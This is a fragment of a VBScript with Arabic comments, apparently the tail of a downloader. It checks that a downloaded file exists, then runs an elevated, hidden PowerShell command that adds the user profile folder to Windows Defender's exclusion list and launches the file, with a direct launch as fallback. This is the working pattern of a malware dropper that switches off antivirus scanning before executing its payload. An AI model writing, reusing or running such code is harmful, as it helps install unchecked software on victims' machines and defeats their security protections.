Set HTTP = Nothing
On Error Goto 0

' التحقق من وجود الملف
Set fso = CreateObject("Scripting.FileSystemObject")
If fso.FileExists(SavePath) Then
    ' نحاول تشغيل الملف مباشرة أولاً
    ' إذا أردت إضافة استثناء، يجب تنفيذ أمر PowerShell بشكل منفصل وبصيغة صحيحة
    
    Dim psCommand
    ' أمر PowerShell لإضافة الاستثناء ثم تشغيل الملف
    ' نستخدم تنسيقًا آمنًا لعلامات الاقتباس
    psCommand = "Add-MpPreference -ExclusionPath '" & UserProfile & "' -Force; Start-Process '" & SavePath & "'"
    
    ' تشغيل PowerShell كمسؤول (runas)
    ' ملاحظة: قد يطلب UAC موافقة المستخدم
    CreateObject("Shell.Application").ShellExecute "powershell.exe", _
        "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command """ & psCommand & """", _
        "", "runas", 0
        
    ' انتظار بسيط للتأكد من بدء العملية (اختياري)
    WScript.Sleep 2000
    
    ' تحقق إضافي: إذا لم يفتح، حاول تشغيله مباشرة بدون PowerShell
    If Not IsProcessRunning(FileName) Then
        WshShell.Run """" & SavePath & """", 1, False
    End If
Else
    MsgBox "تم التنزيل ولكن الملف غير موجود في المسار المتوقع.", 48, "تحذير"
End If

Set fso = Nothing
Set WshShell = Nothing

' دالة مساعدة للتحقق من تشغيل العملية (اختيارية)
Function IsProcessRunning(procName)
    Dim objWMIService, colProcesses, objProcess
    Set objWMIService = GetObject("winmgmts:{impersonationLevel=impersonate}!\\.\root\cimv2")
    Set colProcesses = objWMIService.ExecQuery("Select * from Win32_Process Where Name = '" & procName & "'")
    If colProcesses.Count > 0 Then
        IsProcessRunning = True
    Else
        IsProcessRunning = False
    End If
End Function